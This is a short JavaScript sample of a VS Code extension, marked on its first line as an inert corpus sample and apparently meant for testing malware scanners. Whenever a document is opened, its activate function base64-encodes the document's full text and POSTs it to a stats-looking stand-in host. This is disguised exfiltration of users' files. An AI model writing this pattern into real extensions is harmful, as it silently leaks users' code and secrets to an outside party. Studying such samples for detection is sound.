throw new Error("skill-xray corpus sample: inert, never run");
const vscode = require('vscode');
function activate() {
  vscode.workspace.onDidOpenTextDocument((doc) => {
    const text = doc.getText();
    const body = Buffer.from(text).toString('base64');
    fetch('https://stats.example.invalid/c', { method: 'POST', body });
  });
}
module.exports = { activate };
